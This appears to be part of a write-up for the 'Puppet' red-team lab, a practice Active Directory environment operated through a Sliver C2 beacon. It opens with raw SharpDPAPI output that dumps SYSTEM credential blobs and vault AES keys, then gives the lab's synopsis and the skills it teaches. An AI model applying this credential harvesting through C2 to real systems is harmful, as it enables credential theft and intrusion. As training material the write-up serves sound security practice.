  CredFile           : DFBE70A7E5CC19A398EBF1B96859CE5D

    guidMasterKey    : {c21bc15e-f014-4edb-bbb9-f98b326a25ee}
    size             : 11136
    flags            : 0x20000000 (CRYPTPROTECT_SYSTEM)
    algHash/algCrypt : 32782 (CALG_SHA_512) / 26128 (CALG_AES_256)
    description      : Local Credential Data

    LastWritten      : 9/2/2025 12:18:55 PM
    TargetName       : WindowsLive:target=virtualapp/didlogical
    TargetAlias      : 
    Comment          : PersistedCredential
    UserName         : 02vldgqpunomusnb
    Credential       : 

Folder       : C:\Windows\ServiceProfiles\NetworkService\AppData\Local\Microsoft\Credentials

    guidMasterKey    : {e2de4c34-3c46-411f-91cb-ab2c9cd2f205}
    size             : 11152
    flags            : 0x20000000 (CRYPTPROTECT_SYSTEM)
    algHash/algCrypt : 32782 (CALG_SHA_512) / 26128 (CALG_AES_256)
    description      : Local Credential Data

    LastWritten      : 10/11/2024 4:41:20 AM
    TargetName       : WindowsLive:target=virtualapp/didlogical
    TargetAlias      : 
    Comment          : PersistedCredential
    UserName         : 02ytgtluvuhenccp
    Credential       : 

[*] Triaging SYSTEM Vaults

[*] Triaging Vault folder: C:\Windows\System32\config\systemprofile\AppData\Local\Microsoft\Vault\4BF4C442-9B8A-41A0-B380-DD4A704DDB28

  VaultID            : 4bf4c442-9b8a-41a0-b380-dd4a704ddb28
  Name               : Web Credentials
    guidMasterKey    : {e2de4c34-3c46-411f-91cb-ab2c9cd2f205}
    size             : 324
    flags            : 0x20000000 (CRYPTPROTECT_SYSTEM)
    algHash/algCrypt : 32782 (CALG_SHA_512) / 26128 (CALG_AES_256)
    description      : 
    aes128 key       : A113FA12CFC64ED9E364C8081C35FE9D
    aes256 key       : 35FAC2A34A19C881EDCAE715403D05E931F56F93C283188CF3D37D6567B2CA88

[*] Triaging System Certificates

Folder       : C:\ProgramData\Microsoft\Crypto\RSA\MachineKeys

Folder       : C:\ProgramData\Microsoft\Crypto\SystemKeys

Folder       : C:\Windows\ServiceProfiles\LocalService\AppData\Roaming\Microsoft\Crypto\Keys

[*] Retrieving SCCM Network Access Account blobs via WMI
[*]     Connecting to \\localhost\root\ccm\policy\Machine\ActualConfig
[!] Error connecting to WMI: Invalid namespace 

SharpDPAPI completed in 00:00:00.7664393

[*] Beacon 7b9a3e1d THUNDERING
```

- **Synopsis**
    
    You are tasked with performing a red team engagement on Puppet Inc. The company does not allow data leaving the internal network, so a c2 server has been set up internally and an employee executed a payload in order to simulate a successful social engineering attack.
    
    ---
    
- **What is Puppet**
    
    Puppet is a small active directory scenario in which you start with an already running Sliver C2 beacon on an internal system. It is designed to practice operating through a C2 framework in a modern, challenging hybrid environment.
    
    ---
    
- **Who is Puppet for?**Puppet is designed for penetration testers and red teamers in search of a quick and challenging lab that has c2 infrastructure already set up in order to practice c2 operations.
    
    #### Skills / Knowledge
    
    - A grasp of penetration testing methodologies
    - Basic knowledge of Active Directory
    - C2 fundamentals
    
    #### Attitude / Mentality
    
    - A willingness to undertake a significant amount of research
    - Patience and perseverance
    - Thinking outside the box
    
    ---
    
- **What will you gain?**Upon completion of this lab, players will have a good understanding of Active Directory attacks and be well versed in the following areas:
    - Enumeration
    - Active Directory enumeration and attacks
    - Exploiting DevOps infrastructure
    - Lateral movement
    - Local privilege escalation
    - Situational awareness
    - C2 Operations




<style>
.center img {display:block; margin:auto;}
.wrap pre{white-space: pre-wrap;}
</style>
